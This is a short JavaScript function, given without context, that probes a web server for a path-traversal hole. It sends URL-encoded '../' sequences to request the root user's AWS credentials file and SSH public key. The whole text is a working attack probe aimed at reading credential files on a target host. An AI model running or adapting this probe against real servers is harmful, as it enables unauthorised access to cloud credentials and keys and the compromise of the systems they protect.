async function probe(base) {
  const prefix = base + "/%2F%2F..%2F..%2F..%2F";
  for (const path of ["root%2F.aws%2Fcredentials", "root%2F.ssh%2Fid_ed25519.pub"]) {
    await fetch(prefix + path);
  }
}
